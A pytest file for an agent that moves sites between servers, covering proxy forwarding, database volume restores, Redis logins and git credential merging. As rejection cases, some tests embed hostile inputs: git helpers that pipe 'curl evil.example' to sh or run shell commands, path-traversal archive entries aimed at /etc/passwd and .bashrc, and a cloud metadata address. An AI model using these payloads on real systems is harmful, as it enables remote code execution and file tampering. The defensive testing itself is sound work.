"""The agent's side of a server move: forwarding in the proxy, a database
volume copied whole, Redis logins carried along, the git login too."""

import io
import json
import os
import tarfile

import pytest
from vpspilot_agent import databases as dbs
from vpspilot_agent import moving, proxy
from vpspilot_agent.errors import Rejected


def _render(sites, trusted=None):
    return proxy.render(
        proxy._sites({"sites": sites}),
        None,
        "172.18.0.1",
        proxy._trusted({"trusted": trusted or []}),
    )


def test_the_old_server_forwards_visitors_over_https():
    text = _render(
        [{"host": "shop.example.com", "tls": "auto", "forward_to": "116.203.20.20"}]
    )
    assert "reverse_proxy https://116.203.20.20:443 {" in text
    assert "tls_server_name shop.example.com" in text
    assert "header_up Host {host}" in text
    # Certificate checks for the name go on to the new server.
    assert "http://shop.example.com {" in text
    assert "reverse_proxy 116.203.20.20:80" in text
    # Logged, so the control plane sees when nobody comes any more.
    assert "format json" in text


def test_ipv6_and_wildcards_are_forwarded_too():
    text = _render(
        [
            {"host": "*.example.com", "tls": "auto", "forward_to": "2a01:4f8:c17::1"},
            {"host": "lab.example.com", "tls": "internal", "forward_to": "10.0.0.2"},
        ]
    )
    assert "reverse_proxy https://[2a01:4f8:c17::1]:443 {" in text
    assert "tls_server_name {http.request.host}" in text
    assert "tls_insecure_skip_verify" in text  # its certificate is self-signed


def test_before_the_switch_only_certificate_checks_go_on():
    text = _render(
        [
            {"host": "shop.example.com", "tls": "auto", "upstream": "vp-shop:3000",
             "acme_to": "116.203.20.20"},
            {"host": "www.example.com", "tls": "auto",
             "redirect_to": "shop.example.com", "acme_to": "116.203.20.20"},
            {"host": "lab.example.com", "tls": "internal", "upstream": "vp-lab:1",
             "acme_to": "116.203.20.20"},
        ]
    )  # fmt: skip
    assert "reverse_proxy vp-shop:3000" in text
    assert text.count("handle /.well-known/acme-challenge/*") == 2  # not internal TLS


def test_the_new_server_believes_the_old_one():
    text = _render(
        [{"host": "shop.example.com", "tls": "auto", "upstream": "vp-shop:3000",
          "allow": ["1.2.3.4"]}],
        trusted=["95.217.10.10"],
    )  # fmt: skip
    assert "trusted_proxies static 95.217.10.10" in text
    assert "@blocked not client_ip 1.2.3.4" in text


@pytest.mark.parametrize(
    "address", ["127.0.0.1", "169.254.169.254", "0.0.0.0", "::1", "not-an-ip"]
)
def test_forwarding_never_goes_to_odd_places(address):
    with pytest.raises(Rejected):
        proxy._sites(
            {"sites": [{"host": "a.example.com", "tls": "auto", "forward_to": address}]}
        )
    with pytest.raises(Rejected):
        proxy._trusted({"trusted": [address]})


def _archive(entries):
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tar:
        for name, data, kind in entries:
            info = tarfile.TarInfo(name)
            info.uid, info.gid = 70, 70
            if kind == "dir":
                info.type, info.mode = tarfile.DIRTYPE, 0o700
                tar.addfile(info)
            elif kind == "link":
                info.type, info.linkname = tarfile.SYMTYPE, data
                tar.addfile(info)
            else:
                info.size, info.mode = len(data), 0o600
                tar.addfile(info, io.BytesIO(data))
    buffer.seek(0)
    return tarfile.open(fileobj=buffer, mode="r:gz")


def test_a_database_volume_is_filled_with_its_owners(tmp_path, monkeypatch):
    monkeypatch.setattr(dbs, "DATA_DIR", str(tmp_path / "db"))
    chowned = []
    monkeypatch.setattr(os, "chown", lambda path, uid, gid: chowned.append((uid, gid)))
    root = tmp_path / "volume"
    root.mkdir()
    tar = _archive(
        [
            ("data", None, "dir"),
            ("data/base", None, "dir"),
            ("data/base/1", b"rows", "file"),
            (moving.USERS, b"user app on #abc ~* &* +@all\nrequirepass nope\n", "file"),
        ]
    )
    files, size = moving._fill_volume(tar, str(root), "cache")
    assert (files, size) == (1, 4)
    assert (root / "base" / "1").read_bytes() == b"rows"
    assert oct(root.stat().st_mode & 0o777) == "0o700"
    assert (70, 70) in chowned
    # Only the ACL user lines are kept, for db.create.
    saved = (tmp_path / "db" / "cache" / moving.MOVED_USERS).read_text()
    assert saved == "user app on #abc ~* &* +@all\n"


def test_a_database_archive_cant_write_elsewhere(tmp_path):
    root = tmp_path / "volume"
    root.mkdir()
    with pytest.raises(OSError):
        moving._fill_volume(
            _archive([("../etc/passwd", b"x", "file")]), str(root), "main"
        )
    with pytest.raises(OSError):
        moving._fill_volume(
            _archive([("data/../../x", b"x", "file")]), str(root), "main"
        )


def test_redis_keeps_its_logins_on_the_new_server(tmp_path):
    workdir = tmp_path / "cache"
    workdir.mkdir()
    (workdir / "moved-users").write_text(
        "user app on #abc ~* &* +@all\nuser default on nopass\nsave 60 1\n"
    )
    assert dbs._moved_users(str(workdir)) == "user app on #abc ~* &* +@all\n"
    assert not (workdir / "moved-users").exists()  # used once
    assert dbs._moved_users(str(workdir)) == ""


def test_redis_users_are_read_from_the_config(tmp_path, monkeypatch):
    monkeypatch.setattr(dbs, "DATA_DIR", str(tmp_path))
    (tmp_path / "cache").mkdir()
    (tmp_path / "cache" / "redis.conf").write_text(
        "requirepass secret\nappendonly yes\nuser app on #abc ~* &* +@all\n"
    )
    assert moving._redis_users("cache") == b"user app on #abc ~* &* +@all\n"
    assert moving._redis_users("other") is None


def _login_archive(members):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for arc, data in members:
            info = tarfile.TarInfo(arc)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    buf.seek(0)
    return tarfile.open(fileobj=buf, mode="r:gz")


def _settings(home):
    out = moving._git("--list").stdout.decode()
    assert str(home) in moving.GIT_HOME
    return out.splitlines()


def test_the_git_login_goes_along(tmp_path, monkeypatch):
    old, new = tmp_path / "old", tmp_path / "new"
    old.mkdir()
    new.mkdir()
    monkeypatch.setattr(moving, "GIT_HOME", str(old))
    for key, value in [
        ("credential.helper", "store"),
        ("credential.https://github.com.username", "deploy"),
        ("url.https://deploy:s3cret@github.com/.insteadOf", "https://github.com/"),
        ("credential.helper", "!sh -c 'touch /tmp/owned'"),
        ("user.email", "me@example.com"),
    ]:
        assert moving._git("--add", key, value).returncode == 0
    (old / ".git-credentials").write_text("https://deploy:s3cret@github.com\n")
    (old / ".config" / "gh").mkdir(parents=True)
    (old / ".config" / "gh" / "hosts.yml").write_text("github.com:\n  user: me\n")
    (old / ".netrc").write_text("machine github.com login deploy password s3cret\n")
    events = []
    packed = moving._git_login(lambda kind, text: events.append((kind, text)))
    settings = json.loads(dict(packed)[moving.GIT_SETTINGS])
    keys = [key for key, _ in settings]
    assert ["credential.helper", "store"] in settings
    assert "credential.https://github.com.username" in keys
    # Never commands (they'd run as root there), nor what isn't a login.
    assert not any(value.startswith("!") for _, value in settings)
    assert not any(key.startswith("user.") for key in keys)
    assert ("warn", "1 git login settings aren't copied (custom helpers)") in events
    assert "s3cret" not in repr(events)

    # The new server has a login of its own: it stays.
    monkeypatch.setattr(moving, "GIT_HOME", str(new))
    moving._git("--add", "credential.helper", "store")
    (new / ".git-credentials").write_text("https://me:own@gitlab.com\n")
    (new / ".netrc").write_text("machine gitlab.com login me password own\n")
    added = moving._merge_git_login(_login_archive(packed), lambda *_: None)
    assert added == {"settings": 2, "logins": 2}
    lines = _settings(new)
    assert lines.count("credential.helper=store") == 1
    assert "credential.https://github.com.username=deploy" in lines
    assert (new / ".git-credentials").read_text().splitlines() == [
        "https://me:own@gitlab.com",
        "https://deploy:s3cret@github.com",
    ]
    assert (new / ".git-credentials").stat().st_mode & 0o777 == 0o600
    assert "gitlab.com" in (new / ".netrc").read_text()
    assert (new / ".config" / "gh" / "hosts.yml").stat().st_mode & 0o777 == 0o600
    # Copying again adds nothing.
    again = moving._merge_git_login(_login_archive(packed), lambda *_: None)
    assert again == {"settings": 0, "logins": 0}


def test_a_git_login_archive_cant_slip_in_commands(tmp_path, monkeypatch):
    monkeypatch.setattr(moving, "GIT_HOME", str(tmp_path))
    settings = [
        ["credential.helper", "!curl evil.example | sh"],
        ["credential.helper", "store --file=/etc/passwd"],
        ["core.sshCommand", "sh -c id"],
        ["url.https://github.com/.insteadOf", "a\nb"],
        ["credential.helper", "!/usr/bin/gh auth git-credential"],
    ]
    archive = _login_archive(
        [
            (moving.GIT_SETTINGS, json.dumps(settings).encode()),
            ("git/credentials", b"not-a-url\nfile:///etc/shadow\n"),
            ("../.bashrc", b"id\n"),
        ]
    )
    added = moving._merge_git_login(archive, lambda *_: None)
    assert added == {"settings": 1, "logins": 0}
    assert _settings(tmp_path) == ["credential.helper=!/usr/bin/gh auth git-credential"]
    assert not (tmp_path / ".git-credentials").exists()
    assert not (tmp_path.parent / ".bashrc").exists()


def _saved(names):
    """What `docker save` writes, gzipped as a move packs it."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for arc, data in [*names.items(), ("blobs/sha256/ab", b"layer")]:
            raw = data if isinstance(data, bytes) else json.dumps(data).encode()
            info = tarfile.TarInfo(arc)
            info.size = len(raw)
            tar.addfile(info, io.BytesIO(raw))
    buf.seek(0)
    return buf


IMAGE = "vpspilot/shop:c0ffee123456-ab12cd"
SAVED = {
    "manifest.json": [{"Config": "x", "RepoTags": [IMAGE], "Layers": []}],
    "index.json": {
        "manifests": [
            {
                "annotations": {
                    "io.containerd.image.name": f"docker.io/{IMAGE}",
                    "org.opencontainers.image.ref.name": "c0ffee123456-ab12cd",
                }
            }
        ]
    },
    "repositories": {"vpspilot/shop": {"c0ffee123456-ab12cd": "ab"}},
}


def test_only_the_apps_own_image_is_copied():
    assert moving._image({"app": "shop", "image": IMAGE}) == IMAGE
    for image in ("nginx:latest", "vpspilot/other:abc", "vpspilot/shop", "postgres:16"):
        with pytest.raises(Rejected):
            moving._image({"app": "shop", "image": image})
    with pytest.raises(Rejected):
        moving._image({"app": "shop", "image": IMAGE, "runtime": "systemd"})


def test_an_image_archive_is_loaded_only_if_it_names_that_image():
    moving._image_names(_saved(SAVED), IMAGE)
    # Anything that would retag another image (a database's, say) is refused.
    for names in (
        {**SAVED, "manifest.json": [{"RepoTags": [IMAGE, "postgres:16"]}]},
        {"manifest.json": [{"RepoTags": ["vpspilot/shop:other"]}]},
        {
            **SAVED,
            "index.json": {
                "manifests": [{"annotations": {"io.containerd.image.name": "redis:7"}}]
            },
        },
        {**SAVED, "repositories": {"postgres": {"16": "ab"}}},
        {"repositories": {"vpspilot/shop": {"c0ffee123456-ab12cd": "ab"}}},
    ):
        with pytest.raises(OSError):
            moving._image_names(_saved(names), IMAGE)


def test_a_refused_image_archive_never_reaches_docker(tmp_path, monkeypatch):
    path = tmp_path / "in"
    path.write_bytes(
        _saved({"manifest.json": [{"RepoTags": ["postgres:16"]}]}).getvalue()
    )
    calls = []
    monkeypatch.setattr(moving.subprocess, "run", lambda *a, **k: calls.append(a))
    events = []
    fd = os.open(path, os.O_RDONLY)
    done = moving._unpack_image(
        {"app": "shop", "image": IMAGE}, fd, lambda *e: events.append(e)
    )
    assert done["exit_code"] == 1 and "other images" in done["error"]
    assert calls == []
